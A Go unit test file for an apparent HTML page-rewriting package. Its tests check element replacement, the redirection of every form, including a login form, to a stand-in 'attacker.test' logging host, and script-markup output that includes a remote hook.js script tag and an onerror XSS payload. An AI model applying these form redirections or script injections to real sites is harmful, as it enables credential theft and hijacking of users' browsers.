package dom

import (
	"strings"
	"testing"
)

const page = `<html><head><title>t</title></head><body><div id="x">old</div>` +
	`<form action=/login method=post><input name=u></form><form method=post></form></body></html>`

func apply(t *testing.T, r Rule) string {
	t.Helper()
	r.Name, r.Enabled = "t", true
	res := ApplyRules(page, "", []Rule{r})
	if len(res.Modifications) != 1 {
		t.Fatalf("%s: rule made no change", r.RuleType)
	}
	return res.HTML
}

func TestApplyRulesReplaceElement(t *testing.T) {
	out := apply(t, Rule{RuleType: RuleReplaceElement, CSSSelector: "#x", Payload: "<b>new</b>"})
	if strings.Contains(out, "old") || !strings.Contains(out, "<b>new</b>") {
		t.Fatalf("element not replaced: %s", out)
	}
}

// Every form is redirected, including unquoted actions and forms with none.
func TestApplyRulesModifyFormCoversAllForms(t *testing.T) {
	out := apply(t, Rule{RuleType: RuleModifyForm, Action: ActionReplaceAction, Payload: "http://attacker.test/log"})
	if n := strings.Count(out, `action="http://attacker.test/log"`); n != 2 {
		t.Fatalf("redirected %d of 2 forms: %s", n, out)
	}
}

func TestScriptMarkup(t *testing.T) {
	cases := map[string]string{
		"alert(1)":                     "<script>alert(1)</script>",
		"https://h/hook.js":            `<script src="https://h/hook.js"></script>`,
		"<!-- marker -->":              "<!-- marker -->",
		"<img src=x onerror=alert(1)>": "<img src=x onerror=alert(1)>",
	}
	for in, want := range cases {
		if got := scriptMarkup(in); got != want {
			t.Errorf("scriptMarkup(%q) = %q, want %q", in, got, want)
		}
	}
}
